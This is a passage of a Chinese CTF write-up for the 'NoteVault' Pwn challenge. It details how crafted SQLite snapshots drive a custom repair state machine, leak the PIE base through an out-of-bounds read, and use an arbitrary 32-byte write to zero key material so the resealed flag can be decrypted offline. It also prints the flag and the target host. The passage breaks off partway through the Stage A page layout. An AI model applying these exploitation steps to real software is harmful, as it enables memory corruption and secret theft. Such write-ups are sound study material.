---
title: "长城杯网数智安全大赛2026 - NoteVault"
description: "NoteVault 自定义 SQLite VFS/PCache 修复状态机存在越界读 PIE 泄露与任意地址写，覆盖随机材料后重封装 flag 并离线解密。"
date: 2026-12-27
author: "AlbusPhos"
category: "Pwn"
subcategory: "SQLite VFS & PCache Exploitation"
tags: ["pwn", "sqlite", "vfs", "pcache", "pie-address-leak", "arbitrary-write", "sqlite-file-format-crafting", "state-machine-driving"]
difficulty: "Hard"
my_difficulty: "Insane"
event: "长城杯网数智安全大赛2026"
points: 1000
first_blood: false
cve: []
vuln_type: ["out-of-bounds-read", "arbitrary-address-write", "attacker-controlled-key-material", "cross-request-state-retention"]
technique: ["sqlite-file-format-crafting", "state-machine-driving", "pie-address-leak", "arbitrary-write", "flag-reseal-key-recovery"]
---

## Meta Info

### Challenge Statement

> NoteVault 是一个团队笔记工作区，提供笔记管理、FTS5 全文搜索、Portable Reader 离线阅读，以及 `.nvdb` 快照导入与“兼容性修复”功能。请审计 Portable Reader 二进制 `noted` 与修复流程并获取 flag。

源材料未保留正式题面原文，以上题面根据题目概览与接口侦察信息整理。

### Attachments

| Filename | Size | Type | SHA256 | Notes |
| ------------- | ---------- | --------------- | ------------------ | -------------------- |
| `noted` | 1,980,272 B | ELF 64-bit LSB pie executable, x86-64, static-pie linked, stripped | 未记录（题目远程下载） | 原始附件通过题目 `/api/v1/workspace/portable` 下载 zip 后解压得到；BuildID `d5ccb1e12a8e0bcf79b51e7fd9e80bedce7d401b`；静态链接 glibc + SQLite 3.37.2 + FTS5，Full RELRO/NX/PIE |

### Remote / Target

- Web: `http://web-b40f456e5b.ccb.xctf.org.cn:80/`
- Portable Reader 下载：`/api/v1/workspace/portable`
- 快照修复接口：
  - `POST /api/v1/workspace/import`（`repair=1` 时进入 inspect 阶段）
  - `POST /api/v1/workspace/import/complete`（携带 inspect 阶段返回的 `session` 进入 complete 阶段）

### Environment

| Tool/Component | Version |
| -------------------- | --------------------------- |
| OS | Kali GNU/Linux Rolling x86_64 |
| Python | 3.14.11 |
| Python requests | 2.34.2 |
| file | 5.47 |

### Flag

```
flag{U5E3BGGHcN1qpjjsjt7fEQQVgSnAIk0o}
```

---

## Summary

`noted` 是一个静态链接 glibc、SQLite 3.37.2 与 FTS5 的 stripped PIE，内嵌了自定义 PageCache、自定义 VFS、`hash64` 流密码 seal 记录，以及一条仅对工作数据库生效的 6 状态修复状态机（state 0→5）。Web 后端的 `POST /api/v1/workspace/import`（`repair=1`）与 `POST /api/v1/workspace/import/complete` 通过 `noted --serve` 的 TAB 行协议在同一个 `noted` 进程内执行 `REPAIR_PREVIEW` / `REPAIR_COMMIT`，因此 inspect 阶段推进到的 `state=4` 会被 complete 阶段继承。利用自定义 PageCache 的连续 16 页缓冲区与 `balance_deeper` hook，配合 `reserve=8` 的畸形 SQLite 快照驱动状态机逐级校验；state 3 允许 `len=0x48`，而 scratch 只填充了 `0x40` 字节，越界读出的相邻全局指针 `address_of(0x1e3e60)`（大端）被复制进 overflow page，进而从 preview body 得到 PIE 基址；state 4 提供任意地址 32 字节写，覆盖 `0x1e4e60` 的随机材料 `A/B/C/D` 为全 0 后，`0x14610` 会用完全可预测的 `derived_key` 与 `seal_id` 将真实 flag 重封装到合成页 `M4`，最终从 complete 的 preview body 提取并离线解密得到 flag。

<details>
<summary>Attack Chain Diagram</summary>

```mermaid
graph TD
    A["Portable Reader: noted（static PIE / stripped）"] --> B["REPAIR_PREVIEW：schema 校验 + INSERT 触发 balance_deeper hook"]
    B --> C["state 0→1→2→3→4：读取页 N1/M1/N3 逐级校验"]
    C --> D["state 3：len=0x48 越界读 0x1e2920 → page+0xc0"]
    D --> E["preview body[14333:14341] 泄露 R0 → PIE base"]
    E --> F["构造 Stage B：state 4 页 N4 写入 L=R0+0x1000"]
    F --> G["同 session REPAIR_COMMIT：state 4→5，32 字节零覆盖 A/B/C/D"]
    G --> H["0x14610 以可预测 derived_key/seal_id 重封装 flag 到合成页 M4"]
    H --> I["preview body[6077:] 提取 sealed flag 并离线解密"]
```

</details>

---

## Initial Recon

### Observed Information

```text
$ file noted
noted: ELF 64-bit LSB pie executable, x86-64, static-pie linked, stripped
```

- 大小 `1,980,272` 字节，BuildID `d5ccb1e12a8e0bcf79b51e7fd9e80bedce7d401b`，ELF 类型 `ET_DYN`（PIE）；静态链接 glibc + SQLite 3.37.2 + FTS5；编译信息 `GCC: (Ubuntu 11.4.0-1ubuntu1~22.04.5) 11.4.0`；保护为 Full RELRO、NX、PIE。
- 字符串中可见明显的自定义逻辑：`NoteVault 1.3.0 / NV-SQL 1.3.0 / FTS5`、`REPAIR_PREVIEW`、`REPAIR_COMMIT`、`repair session already started`、`repair state is not committable`、`unsupported schema`、`repair-marker`、`nvfpath1`、`nvgpgno1`。
- 命令行入口：

```text
usage: noted --serve | --init DB | --db DB --list|--search Q|--repair-preview|--stats
```

- 页面 `/import-export` 提供两个关键接口：
  1. `POST /api/v1/workspace/import`：上传 `.nvdb` 快照，参数 `repair=1` 时进入 inspect 阶段，返回 preview 和一次性 `session`；
  2. `POST /api/v1/workspace/import/complete`：上传第二份 `.nvdb` 快照并附带 `session`，进入 complete 阶段。
- HTTP 后端会把请求转发给 `noted --serve`，通过 stdin/stdout 使用 TAB 分隔的行协议通信，包括 `REPAIR_PREVIEW\t<db_path>`、`REPAIR_COMMIT\t<db_path>`，以及 `LIST`、`STATS`、`GETNOTE`、`DELETE`、`CREATE`、`SEARCH`。
- inspect 阶段在进程全局状态中把状态机推进到 `state=4`；complete 阶段只允许在 `state==0` 或 `state==4` 时执行，并在同一进程中继续触发 `state 4 -> 5`。实际验证中，带着同一个 session 调用 complete 成功拿到了仅 `state=5` 才能返回的合成页数据，确认 session 生命周期内复用了同一个 `noted` 进程。

### Decision Reasoning

基于以上信息的方向判断：

- 题目核心不在常规笔记 CRUD，而在 `.nvdb` 快照“兼容性修复”路径 → 优先审计 `REPAIR_PREVIEW` / `REPAIR_COMMIT`、自定义 VFS 与状态机。
- `noted` 为 Full RELRO + NX + PIE 的静态 PIE → GOT 不可写、栈不可执行、地址随机化，直接劫持控制流不可行；但状态机把自身地址的大端字节放在固定偏移 `0x1e2920`，且 state 4 存在任意地址写原语，明显指向“先泄露 PIE 基址、再覆盖全局随机材料”的路线。
- `/app/flag` 在降权前被读取并立即重封装，明文随后清除 → 目标不是直接读文件，而是让程序在 state 4 重封装 flag 后，通过 state 5 的合成 overflow page 把新的 sealed flag 输出到 preview body。
- 自定义 PageCache 将 16 个页缓冲区一次性连续分配，且 `xFetch` 优先占用第一个空槽 → 只要控制读页顺序，就能让 page 2 与 page 3 落在相邻 slot，为 `balance_deeper` hook 的跨页检查创造条件。
- inspect 与 complete 共用同一个 `noted --serve` 进程 → 可以把“状态推进 + PIE 泄露”放在 Stage A，再带同一 session 提交 Stage B 完成任意写和 flag 重封装。

---

## Workflow

### Step 1: `noted` 逆向概览

`noted` 是 stripped 的静态 PIE，核心自定义代码分布在以下地址：

| 功能 | 地址 |
|---|---|
| `main` / `--serve` 主循环 | `0xfdc0` |
| 错误输出 | `0x11a40` |
| Base64 编码 | `0x11770` |
| PRAGMA 取值 helper | `0x116e0` |
| 创建笔记 | `0x11e70` |
| 列出笔记 | `0x120c0` |
| 搜索笔记 | `0x122c0` |
| 统计 | `0x124e0` |
| 快照 schema 校验 | `0x12650` |
| 预览输出 | `0x12b20` |
| `REPAIR_PREVIEW` 主逻辑 | `0x12d10` |
| 64-bit hash `hash64` | `0x10db0` |
| `hash(H, x)` helper | `0x10eb0` |
| `state 0 -> 1` hook | `0x10cf0` |
| `state 1/2` 页校验 | `0x11200` |
| 自定义 PCache 方法 | `0x10f30` ~ `0x11a90` |
| 自定义 VFS `xRead` | `0x148d0` |
| 自定义 VFS `xWrite` | `0x11070` |
| 自定义 VFS `xOpen` | `0x15f40` |
| 流密码 | `0x14200` |
| Seal 记录 | `0x142b0` |
| 解封记录 | `0xcd280` |
| 运行时初始化 | `0x14360` |
| 重新封装 flag / 生成合成页 | `0x14610` |
| SQLite `balance`（内联 `balance_deeper`） | `0x329f0` |
| SQLite `balance_deeper` 自定义 hook | `0x33070` 附近 |

逆向时先通过字符串 xref 定位自定义函数，再把 `noted` 与 SQLite 3.37.2 源码对照，确认哪些是 challenge patch。

### Step 2: 启动初始化、固定 key 与 seal/流密码

#### 启动流程

`main`（`0xfdc0`）执行的关键步骤：

1. 调用 `sqlite3_config(SQLITE_CONFIG_PCACHE2, ...)` 注册自定义 PageCache。
2. 通过 `getrandom` 系统调用（编号 `0x13e`）读取 32 字节随机数，放到 `0x1e4e60 ~ 0x1e4e7f`。
3. 把全局地址 `0x1e3e60` 的自身地址按大端写入：

```text
0x1e3e60 + 0x1020 = 0x1e4e80
```

即 `0x1e4e80` 处保存的是 `address_of(0x1e3e60)` 的大端字节序列。

4. 把从 `0x1e4e80` 读出的 qword 再写到 `0x1e2920`。因为小端 qword 读取再小端写回，内存字节不变，所以 `0x1e2920` 保存的仍然是 `address_of(0x1e3e60)` 的大端字节序列。
5. 调用 `0x14360`：
   - 推导固定的 16 字节 key `K`；
   - 解封两个内置 seal 记录；
   - 读取 `/app/flag`；
   - 用固定 key `K` 把 flag 重新 seal 到 `0x1e3a40`。
6. 调用 `setresgid(1000,1000,1000)` / `setresuid(1000,1000,1000)` 降权。
7. 注册自定义 VFS，设为默认 VFS。

> `/app/flag` 是在降权之前读取的，之后明文会被清除，只留下 seal 后的 flag 和内存中的随机材料。

#### 固定 key 与内置 seal 记录

`0x14360` 用 `0x19a470`、`0x19a480`、`0x19a4a0` 附近的 rodata 字节推导 16 字节 key，最终得到：

```text
K = 94 55 94 db 8f a7 72 ce ce 87 ba dd e9 7b 57 38
```

该 key 保存在全局 `0x1e4e90 ~ 0x1e4e9f`。

`0x19a4f0` 和 `0x19a4d0` 各是一个 sealed record：

- `0x19a4f0` 的 ID 为 `nvgpgno1`
  - 解密结果为 `00 00 02 00`
  - 经过 bswap 后存到 `0x1e3a20`，值为 `0x200`
- `0x19a4d0` 的 ID 为 `nvfpath1`
  - 解密结果为 `/app/flag`

#### Seal / Open 记录格式

`0x142b0` 负责 seal：

```text
record:
  [0x00..0x07]  ID       (Big-Endian u64)
  [0x08..0x0b]  len      (Big-Endian u32)
  [0x0c..0x0f]  fnv      (Big-Endian u32, FNV-1a of plaintext)
  [0x10..]      ciphertext
```

密文使用 `0x14200` 的流密码生成：

```python
for i, c in enumerate(plaintext):
    block_index = i // 8
    ks = hash64(key, block_index ^ id_value)
    ks_bytes = ks.to_bytes(8, 'big')
    ciphertext[i] = c ^ ks_bytes[i % 8]
```

`hash64`（`0x10db0`）是一个自定义的 28 轮 64-bit hash/mixer，不是标准算法（代码用到的 `MASK64`、`rol64`、`rol32`、`ror32` 定义见 Step 12 的加密/解密辅助函数）：

```python
def hash64(key, x):
    rcx = int.from_bytes(key[0:8], "big")
    rdx = int.from_bytes(key[8:16], "big")
    rsi = 0x4e5641554c545631
    arr = []

    for _ in range(28):
        rdi = (rsi << 13) & MASK64
        rsi ^= rdi
        rdi = rsi >> 7
        rdi ^= rsi
        rsi = (rdi << 17) & MASK64
        rsi ^= rdi

        rdi = (rcx + rdx + rsi) & MASK64
        rcx >>= 23
        rdi = rol64(rdi, 9)
        rcx ^= rdi
        rdx ^= rcx
        rdi = rcx >> 32
        rdx = rol64(rdx, 17)
        rdx = (rdx + 0x6d5a56e1) & MASK64
        arr.append((rdi ^ rcx ^ rdx) & 0xffffffff)

    eax = x & 0xffffffff
    esi = (x >> 32) & 0xffffffff
    for i in range(28):
        edx = arr[i]
        ecx = (eax >> 13) & 0xffffffff
        edx ^= eax
        ecx ^= esi
        edx = (edx * 0x6d5a56e1) & 0xffffffff
        esi_tmp = rol32(edx, 7)
        edx = (edx + 0x27d4eb2f) & 0xffffffff
        edx = ror32(edx, 11)
        ecx ^= esi_tmp
        esi = eax
        edx ^= ecx
        eax = (edx ^ 0xa5c39e71) & 0xffffffff

    return ((eax << 32) | (esi & 0xffffffff)) & MASK64
```

`0xcd280` 负责解封：

- 检查 `record_len == len + 16`
- 用全局固定 key `0x1e4e90` 解密
- 用 FNV-1a 校验明文
- 校验通过返回明文长度，否则返回 `-1`

### Step 3: 全局状态变量

| 地址 | 含义 |
|---|---|
| `0x1e3a20` | 解密 `nvgpgno1` 得到的常数 `0x200` |
| `0x1e3a24` | magic1 = `((H >> 4) & 0xf) + 0x20` |
| `0x1e3a28` | `H = FNV1a32(BE(schema_version) \|\| BE(user_version) \|\| BE(application_id))` |
| `0x1e3a2c` | tamper 标志 |
| `0x1e3a30` | state5 合成页的页号（state4 结束后设为 `M4`） |
| `0x1e3a40` | 启动时 seal 后的 `/app/flag` |
| `0x1e3e60` | `0x1000` 字节合成页缓冲区（“修复页”） |
| `0x1e4e60` | 32 字节 `getrandom` 随机数 |
| `0x1e4e80` | 指向 `0x1e3e60` 的大端指针 |
| `0x1e4e90` | 固定 16 字节 key `K` |
| `0x1e4ea0` | 当前自定义 PageCache 对象指针 |
| `0x1e4ea8` | state1 目标页号 `N1 = (H & 0xf) + 0x10` |
| `0x1e4eb0` | `/app/flag` sealed record 长度 |
| `0x1e4eb8` | state4 目标页号 `N4 = ((H >> 12) & 0xf) + 0x40` |
| `0x1e4ebc` | state3 目标页号 `N3 = ((H >> 8) & 0xf) + 0x30` |
| `0x1e4ec0` | state4 页 magic 值 `M4 = 0x200 + (H & 0x1ff)`，也是 state5 合成页页号 |
| `0x1e4ec4` | 修复状态机 `state`（0~5） |
| `0x1e28e0` | `0x40` 字节 scratch（state3 使用） |
| `0x1e2920` | 位于 `0x1e28e0 + 0x40`，保存 `address_of(0x1e3e60)` 的大端字节 |

### Step 4: 自定义 SQLite PageCache

#### 注册与方法表

`main` 通过 `sqlite3_config(SQLITE_CONFIG_PCACHE2, 0x1de320)` 注册自定义 PageCache 方法表：

```text
0x1de320: version = 2
0x1de330: xInit       = 0x10f30
0x1de338: xShutdown   = 0x10f40
0x1de340: xCreate     = 0x130c0
0x1de348: xCachesize  = 0x10f50
0x1de350: xPagecount  = 0x10f60
0x1de358: xFetch      = 0x11a90
0x1de360: xUnpin      = 0x10f90
0x1de368: xRekey      = 0x10fd0
0x1de370: xTruncate   = 0x11010
0x1de378: xDestroy    = 0x119b0
```

#### 16 槽 PageCache 结构

`xCreate(szPage, szExtra, bPurgeable)` 在 `0x130c0`：

1. `calloc(1, 0x220)` 分配 cache 对象。
2. `malloc(szPage * 16)` 分配 **16 个页数据缓冲区**。
3. `calloc(16, szExtra)` 分配 16 个 `pExtra` 区域（PgHdr + MemPage 空间）。

cache 对象布局：

```text
+0x000  szPage         (u32)
+0x004  szExtra        (u32)
+0x008  pBufArray      (16 * szPage)
+0x010  pExtraArray    (16 * szExtra)
+0x018  16 个 slot，每个 0x20 字节
+0x218  eviction cursor
```

每个 slot（`0x18 + 0x20*i`）：

```text
+0x00  key       (u32)
+0x04  valid     (u32)
+0x08  pinned    (u32)
+0x10  pBuf      (指向 pBufArray + i*szPage)
+0x18  pExtra    (指向 pExtraArray + i*szExtra)
```

#### 关键特性：页缓冲区连续

`pBufArray = malloc(szPage * 16)`，所以：

```text
pBuf(slot i+1) == pBuf(slot i) + pageSize
```

当 `pageSize` 为 4096 时：

```text
slot[i].pBuf + 0x1000 == slot[i+1].pBuf
```

这正是后面 `balance_deeper` hook 能读取“相邻缓存页”的基础。`xFetch` 的分配策略是优先返回第一个 `valid == 0` 的空闲槽，因此新页会按 slot 0、1、2… 顺序占用。只要控制好读取顺序，就能让：

```text
slot 0 = page 1
slot 1 = page 2 (notes 根页)
slot 2 = page 3 (溢出页)
```

### Step 5: 自定义 VFS 与 `REPAIR_PREVIEW` / `REPAIR_COMMIT`

#### 自定义 VFS

`main` 先复制默认 VFS 结构体，把名字改成 `gconv`（`0x1afb49`），设置 `szOsFile = 0x18`，覆盖 `xOpen = 0x15f40`，然后调用 `sqlite3_vfs_register(..., makeDflt=1)`。

`0x15f40` 包装的 `sqlite3_file`：

```text
pFile + 0x00  自定义 io_methods 指针（0x1d8a40）
pFile + 0x08  原始 VFS 分配的 inner sqlite3_file
pFile + 0x10  flag：当前打开的文件是否等于全局记录的“工作数据库”路径
```

全局 `0x1e2a20` 保存当前打开路径（在 patched `openDatabase` `0x1b560` 中写入）。只有目标数据库文件的 `pFile->flag == 1`，自定义 VFS 的特殊状态机逻辑才生效。

`openDatabase` 还会执行：

```sql
PRAGMA cache_size=16;
PRAGMA journal_mode=OFF;
PRAGMA synchronous=OFF;
PRAGMA temp_store=MEMORY;
PRAGMA mmap_size=0;
```

`mmap_size=0` 会禁用 xFetch/mmap，避免绕过普通 `xRead` 逻辑。

#### `REPAIR_PREVIEW` 逻辑（`0x12d10`）

1. 调用 `0x12650` 校验 schema：
   - `SELECT type,name,rootpage FROM sqlite_schema;`
   - 只允许 `notes` 表（且 `rootpage != 0`）以及名字以 `notes_fts` 开头的表/shadow 表；
   - 其他对象都会失败；
   - `PRAGMA table_xinfo(notes);` 必须恰好三列：`id INTEGER`、`title TEXT`、`body BLOB`。
2. 要求 `state == 0`，否则输出 `repair session already started`。
3. 清空 `0x1e3e60` 的 `0x1000` 字节，重置 `0x1e3a30`、`0x1e3a2c`。
4. 依次读取：

```sql
PRAGMA schema_version;
PRAGMA user_version;
PRAGMA application_id;
```

5. 计算：

```python
H = fnv1a32(
    schema_version.to_bytes(4, 'big')
    + user_version.to_bytes(4, 'big')
    + application_id.to_bytes(4, 'big')
)
```

6. 计算并写入全局：

```text
N1 = (H & 0xf) + 0x10
M1 = ((H >> 4) & 0xf) + 0x20
N3 = ((H >> 8) & 0xf) + 0x30
N4 = ((H >> 12) & 0xf) + 0x40
M4 = 0x200 + (H & 0x1ff)

[0x1e4ea8] = N1
[0x1e3a24] = M1
[0x1e4ebc] = N3
[0x1e4eb8] = N4
[0x1e4ec0] = M4
[0x1e3a28] = H
```

7. 执行：

```sql
SELECT substr(body,1,4092) FROM notes WHERE id=1;
```

**重要：这条语句的返回值被忽略**（`0x12e61` 调用 `sqlite3_exec` 后没有检查 `eax`）。

8. 执行：

```sql
INSERT INTO notes(title,body) VALUES('repair-marker','repair-marker');
```

如果 INSERT 失败，输出 `sqlite3_errmsg(db)`。

9. 调用 `0x12b20` 输出 PREVIEW：

```sql
SELECT id,title,body FROM notes WHERE id=1;
```

输出格式：

```text
PREVIEW\t<id>\t<base64(title)>\t<base64(body)>\n
```

#### `REPAIR_COMMIT`

1. 检查 `state`：只有 `state == 0` 或 `state == 4` 才允许继续，其他状态输出 `repair state is not committable`。
2. 调用 `0x12650` schema 校验。
3. 调用 `0x12b20` preview。

也就是说，要从 state 4 推进到 state 5，inspect 阶段必须把状态推进到 `state=4`；complete 阶段只允许在 `state==0` 或 `state==4` 时执行，并且不会重新读取 PRAGMA / 重新计算 H，而是沿用第一次留下的全局目标页号与 H。

#### `hash(H, x)` 的计算

`0x10eb0` 等价于：

```python
def hash8(H, x):
    return fnv1a32(struct.pack('>II', H, x))
```

即对 8 字节 `BE32(H) || BE32(x)` 做 FNV-1a32。

### Step 6: 状态机 state 0 -> 5 的完整流转

#### state 0 -> 1：`balance_deeper` hook

SQLite 的 `balance()` 在 `0x329f0`，里面内联了 `balance_deeper`。在 `copyNodeContent(pRoot, pChild, &rc)` 之后，`0x33070` 处插入了自定义检查：

```c
if (pRoot->pgno == 2
    && pRoot->nCell == 3
    && pRoot->nFree <= 0x1c
    && pRoot->aData[0] == 0x0d          // table leaf
    && pBt->pageSize == 0x1000
    && pBt->usableSize == 0xff8
    && pRoot->aData[0x1000] == 0xff
    && pRoot->aData[0x1001] == 0xff)
{
    *(u16 *)(pRoot->aData + 0x1000) = 0;
    hook_10cf0(pRoot->aData + 0x1000);
}
```

`0x10cf0` 的检查：

1. 当前 `state == 0`；
2. `0x1e4ec0`、`0x1e4ebc`、`0x1e4eb8`、`0x1e4eb0` 均非零；
3. 在 PageCache（全局 `0x1e4ea0`）中查找一个 `key == 3`、`valid != 0`、`pBuf == rdi` 的 slot；
4. 检查 `rdi[0] == 0 && rdi[1] == 0`；
5. 检查 `BE16(rdi+2) == [0x1e4ea8]`，即 `N1`；
6. 满足后设置 `state = 1`。

因此需要：

- `page 2` 和 `page 3` 在 PageCache 中占据相邻 slot；
- `page 2->aData + 0x1000 == page 3->pBuf`；
- `page 3` 的前 4 字节为：

```text
ff ff 00 N1
```

hook 清零前两字节后变成 `00 00 00 N1`，`BE16(rdi+2)` 正好是 `N1`，同时它又成为 SQLite 后面的溢出页链指针。在一个 `pageSize=4096`、`reserve=8` 的数据库里，`page 2` 的 slot 紧邻 `page 3` 的 slot 时正好满足。

#### state 1 -> 2：读取页 `N1`

当 `xRead` 读到页号 `N1`（即页索引 `N1 - 1`）时，`0x11200` 检查页内容：

```text
BE32(page[0:4]) == M1
BE32(page[4:8]) == hash8(H, N1)
```

满足则设置 `state = 2`。

#### state 2 -> 3：读取页 `M1`

当 `xRead` 读到页号 `M1` 时，检查：

```text
BE32(page[0:4]) == N3
BE32(page[4:8]) == hash8(H, M1)
```

满足则设置 `state = 3`。

#### state 3 -> 4：读取页 `N3`，同时产生信息泄露

当 `xRead` 在 `state == 3` 读到页索引 `N3 - 1`，且 `iAmt == 0x1000`：

1. 先调用原始 `xRead` 从磁盘读入 4096 字节。
2. 检查：

```text
BE32(page[0:4]) == N4
BE32(page[4:8]) == hash8(H, N3)
```

3. 读取 `u16 len = BE16(page[8:10])`，要求 `len <= 0x48`。
4. 把 `page[0x0a:0x4a]` 的 **64 字节**复制到全局 `0x1e28e0 ~ 0x1e291f`。
5. 如果 `len > 0`，把 `0x1e28e0` 开始的 `len` 字节复制回 `page[0x80 : 0x80 + len]`。
6. 设置 `state = 4`。

漏洞点：

- 只填充了 `0x1e28e0` 开始的前 `0x40` 字节；
- 但是允许 `len <= 0x48`；
- `0x1e28e0 + 0x40 = 0x1e2920`；
- `0x1e2920` 保存着 `address_of(0x1e3e60)` 的大端字节；
- 当 `len == 0x48` 时，多复制的最后 8 字节就是 PIE 地址。

这些字节会被写进页缓冲区 `page+0xc0` 处，而该页是笔记的 overflow page，最终会随 preview body 一起输出，形成 **PIE 地址泄露**。

#### state 4 -> 5：任意地址 32 字节写 + 重封装 flag

当 `xRead` 在 `state == 4` 读到页索引 `N4 - 1`，且 `iAmt == 0x1000`：

1. 调用原始 `xRead` 读页。
2. 检查：

```text
BE32(page[0:4]) == M4
BE32(page[4:8]) == hash8(H, N4)
```

3. 从 `page[8:16]` 读取 8 字节大端整数 `L`（`L != 0`）。
4. 把 `page[0x10:0x30]` 的 32 字节复制到绝对地址 `L`：

```c
memcpy((void *)L, page + 0x10, 32);
```

反汇编对应：

```asm
14ba2: sub    r14, rax                ; r14 = zBuf - L
14ba8: movzx  edx, byte [r14+rax+0x10]
14bae: add    rax, 1
14bb2: mov    byte [rax-1], dl        ; 写入地址 L + i
14bb5: cmp    rax, rcx
14bb8: jne    14ba8
```

5. 检查：
   - `[0x1e3a2c] == 0`（tamper 标志）
   - `[0x1e4ec4] == 4`
   - `[0x1e3a30] == 0`
   - `[0x1e4eb0] != 0`（sealed flag 存在）
6. 调用 `0x14610`：
   - 用固定 key `K` 解开 `0x1e3a40` 中的真实 flag；
   - 用随机材料推导新的 key / id；
   - 把 flag 重新 seal 到 `0x1e3e64`；
   - 设置 `[0x1e3a30] = M4`；
   - 返回 0，随后 `0x14bee` 设置 `state = 5`。

#### state 5：合成页

`xRead` 在 `state == 5` 时，如果读取页索引等于：

```text
[0x1e3a30] - 1 == M4 - 1
```

即页号 `M4`，就直接把 `0x1e3e60` 的 4096 字节复制到 `zBuf` 返回，而不读取磁盘。因此页 `M4` 会变成内容为：

```text
0x1e3e60[0x000:0x004] = 00 00 00 00
0x1e3e60[0x004:...]   = sealed flag record
```

的合成溢出页。

### Step 7: 重封装 flag 的密钥推导（`0x14610`）

设：

```text
R0 = address_of(0x1e3e60)        # 从 0x1e4e80 以 Big-Endian 读出
H  = [0x1e3a28]
A  = BE64(bytes[0x1e4e60:0x1e4e68])
B  = BE64(bytes[0x1e4e68:0x1e4e70])
C  = BE64(bytes[0x1e4e70:0x1e4e78])
D  = BE64(bytes[0x1e4e78:0x1e4e80])
```

常量：

```text
MAGIC1 = 0x4e5646534e415032
MAGIC2 = 0xa5c39e71d36b4c21
MAGIC3 = 0x6e76666461746132
K      = 94 55 94 db 8f a7 72 ce ce 87 ba dd e9 7b 57 38
```

令：

```python
mid = H ^ (H << 32) ^ MAGIC1
k1 = hash64(K, rol64(R0, 17) ^ mid ^ A ^ D)
k2 = hash64(K, mid ^ C ^ ror64(R0, 23) ^ B ^ MAGIC2)

derived_key = k1.to_bytes(8, 'big') + k2.to_bytes(8, 'big')

seal_id = (
    rol64(R0, 13)
    ^ (H << 32)
    ^ A ^ B ^ C ^ D
    ^ MAGIC3
)
```

然后 `0x142b0` 用 `derived_key` 和 `seal_id` 对 flag 明文重新 seal，输出到 `0x1e3e64`。

如果攻击者能用 `state 4` 的 32 字节任意写把 `0x1e4e60` 的 `A/B/C/D` 覆盖为已知值（例如全 0），那么：

- `R0` 已通过 state3 泄露；
- `H` 已知；
- `A/B/C/D` 已知（全 0）；
- `K` 从二进制中已知。

于是 `derived_key` 和 `seal_id` 都完全已知，泄露出的合成页就能离线解密。

### Step 8: 最终打法与参数选择

两个原语：

1. **信息泄露**
   - state3 的 `len` 检查为 `<= 0x48`，但 scratch 只填了 `0x40` 字节；
   - `len=0x48` 时会从 `0x1e2920` 多复制 8 字节；
   - `0x1e2920` 保存 `address_of(0x1e3e60)` 的大端地址；
   - 泄露值 `R0` 直接给出 PIE base：

```python
base = R0 - 0x1e3e60
```

2. **32 字节任意地址写**
   - state4 从页里的 `page[8:16]` 读取绝对地址 `L`；
   - 把 `page[0x10:0x30]` 的 32 字节写到 `L`；
   - 没有 ASLR 泄露时是死路；有了 state3 的泄露后，可以直接定位任何 PIE 全局变量。

最终打法：

1. inspect 上传 **Stage A** 快照：把状态推进到 `state=4`，同时通过 state3 额外复制 8 字节泄露 `R0`，返回的 preview body 里携带 `R0`。
2. 计算：

```text
L = R0 + (0x1e4e60 - 0x1e3e60)
  = R0 + 0x1000
```

`0x1e4e60` 正是 32 字节随机数缓冲区。

3. 构造 **Stage B** 快照：页 `N4` 满足 state4 校验；`L = R0 + 0x1000`；`page[0x10:0x30] = 32 个 0`；overflow 链为 `N4 -> M4`。
4. 带同一个 session 调用 complete：`REPAIR_COMMIT` 看到 `state=4`，校验 schema 后执行 preview；读取页 `N4` 触发 state4，覆盖 `0x1e4e60` 的随机数为全 0；`0x14610` 用已知随机材料重新 seal flag，写入合成页；继续读取页 `M4`，state5 返回合成页；preview body 泄露 sealed flag。
5. 用泄露的 `R0`、已知的 `H`、全 0 的 `A/B/C/D`、已知固定 key `K` 计算 `derived_key` 与 `seal_id`，解密得到 flag。

本 exploit 选择的参数：

```text
schema_version  = 1
user_version    = 6
application_id  = 16
```

计算得到：

```text
H  = 0x0907da00
N1 = 16
M1 = 32
N3 = 58
N4 = 77
M4 = 512
```

相关 hash：

```text
hash8(H, 16) = 0x964c72db
hash8(H, 32) = 0xa64c8c0b
hash8(H, 58) = 0xb04c9bc9
hash8(H, 77) = 0xc14cb68c
```

因为 `M4=512`，Stage B 数据库至少需要包含第 512 页，文件大小约为 `512 * 4096 = 2,097,152` 字节。

#### reserve=8 的坑与模板库

state0->1 hook 要求：

```text
pageSize  == 0x1000
usableSize == 0xff8
```

也就是数据库必须满足：

```text
page_size = 4096
reserve   = 8
usable    = 4088
```

不能先创建一个 reserve=0 的数据库再把 header 第 20 字节改成 8：

- 旧页面的 cell 内容会延伸进最后 8 字节；
- SQLite 3.37.2 会认为 `database disk image is malformed`。

正确做法：

1. 先手工构造一个空的 page 1，头部就写好 `reserve = 8`；
2. 注意 offset 52 的 auto-vacuum 字段必须为 0（否则 page 2 会变成 ptrmap 页，notes 根页会变成 3）；
3. 然后用 `noted --init r8.db` 让 SQLite 按 `usableSize=4088` 正常创建 schema 和 FTS5 shadow 表；
4. 这样 notes rootpage 就是 2。

### Step 9: Stage A 快照与 PIE 泄露

#### 页面结构

- `page size = 4096`
- `reserve = 8`
- `page 1`：合法的 `sqlite_schema`
- `page 2`：`notes` 表的根页，table leaf，3 个 cell，`nFree <= 0x1c`
- `page 3`：row1 的第一个 overflow page
- `page 4~7`：保留 `notes_fts_*` shadow 表的模板页（schema 只需要名字满足校验，查询路径不会访问它们）
- `page 16、32、58`：状态机校验页
- 总页数 80（DB 文件 327,680 字节）

`page 2` 的三个 cell：

| 行 | title | body_len | payload_len | nLocal | cell_size | 溢出 |
|---|---|---:|---:|---:|---:|---|
| row1 | `A` | 18229 | 18236 | 1900 | 1908 | 4 页：3 -> 16 -> 32 -> 58 |
| row2 | `B` | 1060 | 1066 | 1066 | 1069 | 无 |
| row3 | `C` | 1073 | 1079 | 1079 | 1082 | 无 |

总 cell 大小：

```text
1908 + 1069 + 1082 = 4059
nFree = 4088 - (8 + 2*3) - 4059 = 15
```

`page 2` 布局：

```text
cell pointer array:
  ptr[0] = 2180  (row1)
  ptr[1] = 1111  (row2)
  ptr[2] = 29    (row3)

cell content:
  row3 @ 29
  row2 @ 1111
  row1 @ 2180
```

row1 的 payload 长度 18236，`nLocal=1900`，剩余：

```text
18236 - 1900 = 16336 = 4 * 4084
```

刚好是 4 个完整 overflow 页。

#### 关键页内容

- page 3：

```text
bytes 0..3 = 0xff ff 00 10   (0xffff0010)
bytes 4..  = body data
```

